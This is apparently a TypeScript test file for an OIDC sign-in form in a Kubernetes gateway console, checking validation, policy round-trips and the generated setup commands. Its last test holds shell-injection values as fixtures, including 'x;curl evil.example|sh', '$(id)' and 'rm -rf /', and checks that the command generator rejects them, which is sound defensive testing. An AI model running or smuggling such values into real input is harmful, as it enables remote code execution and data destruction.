import assert from "node:assert/strict";
import { test } from "node:test";
import type { AuthPolicy } from "../api/types.ts";
import { emptyForm, formProblems, formSpec, policyForm, readOnlyWhy, setupCommands, shellQuote, type SignInForm } from "./signin.ts";

const good: SignInForm = {
  ...emptyForm(),
  name: "console-login",
  route: "admin",
  issuer: "https://idp.example.com/realms/staff",
  authorizationEndpoint: "https://idp.example.com/auth",
  tokenEndpoint: "https://idp.example.com:8443/token",
  caConfigMaps: "idp-ca",
  clientID: "shop-console",
  clientSecret: "shop-console-oidc",
  scopes: "openid email",
  jwksURI: "https://idp.example.com/certs",
  claimHeaders: "email=x-user-email",
};

test("a sound form has no problems and writes oidc alone", () => {
  assert.deepEqual(formProblems(good), []);
  const spec = formSpec(good);
  assert.equal(spec.jwt, undefined);
  assert.equal(spec.extAuth, undefined);
  assert.deepEqual(spec.oidc?.clientSecretRef, { name: "shop-console-oidc" });
  assert.deepEqual(spec.oidc?.scopes, ["openid", "email"]);
  assert.deepEqual(spec.oidc?.jwks, { uri: "https://idp.example.com/certs", caCertificateRefs: [{ name: "idp-ca" }] });
  // Empty optional fields are left out, not sent empty.
  assert.ok(!("endSessionEndpoint" in spec.oidc!));
  assert.ok(!("redirectPath" in spec.oidc!));
});

test("the form refuses what the control plane would", () => {
  const cases: [Partial<SignInForm>, string][] = [
    [{ authorizationEndpoint: "http://idp.example.com/auth" }, "authorizationEndpoint"],
    [{ authorizationEndpoint: "https://idp.example.com/a b" }, "authorizationEndpoint"],
    [{ authorizationEndpoint: "https://idp.example.com/a?x=1" }, "authorizationEndpoint"],
    [{ authorizationEndpoint: "https://idp.example.com:/a" }, "authorizationEndpoint"],
    [{ tokenEndpoint: "https://idp.example.com/a%zz" }, "tokenEndpoint"],
    [{ scopes: "email" }, "scopes"],
    [{ caConfigMaps: "" }, "caConfigMaps"],
    [{ redirectPath: "/cb", signoutPath: "/cb" }, "signoutPath"],
    [{ clientSecret: "Not_A_Name" }, "clientSecret"],
    [{ jwksKind: "service", jwksService: "keys", jwksPort: "0", jwksPath: "/k" }, "jwksPort"],
    [{ claimHeaders: "email=X-Upper" }, "claimHeaders"],
  ];
  for (const [change, field] of cases) assert.ok(formProblems({ ...good, ...change }).includes(field as keyof SignInForm), JSON.stringify(change));
});

test("a policy reads back into the same form", () => {
  const p: AuthPolicy = { metadata: { namespace: "shop", name: "console-login" }, spec: formSpec(good) };
  assert.deepEqual(formSpec(policyForm(p)), formSpec(good));
});

test("a JWT or authorization service makes a policy read-only here", () => {
  const target = { group: "gateway.networking.k8s.io", kind: "HTTPRoute", name: "api" } as const;
  assert.equal(readOnlyWhy({ metadata: { namespace: "s", name: "a" }, spec: { targetRef: target, jwt: {} } }), "jwt");
  assert.equal(readOnlyWhy({ metadata: { namespace: "s", name: "a" }, spec: { targetRef: target, extAuth: {}, oidc: formSpec(good).oidc } }), "jwt");
  assert.equal(readOnlyWhy({ metadata: { namespace: "s", name: "a" }, spec: { targetRef: target, oidc: formSpec(good).oidc } }), null);
});

test("the setup commands hold placeholders, never a secret", () => {
  const c = setupCommands("shop", good);
  assert.match(c, /--type=mxwaf\.matrixplus\.io\/oidc-client/);
  assert.match(c, /create secret generic 'shop-console-oidc'/);
  assert.match(c, /<client secret from the provider>/);
});

test("a stored name that is not a Kubernetes name never reaches the commands", () => {
  for (const evil of ["x;curl evil.example|sh", "$(id)", "a'b", "`id`", "a b", "A\nrm -rf /"]) {
    const c = setupCommands("shop", { clientSecret: evil, caConfigMaps: evil });
    assert.ok(!c.includes(evil), evil);
    assert.match(c, /'<secret-name>'/);
  }
  assert.match(setupCommands("$(id)", good), /kubectl -n '<namespace>'/);
  assert.equal(shellQuote("a'b"), `'a'\\''b'`);
});
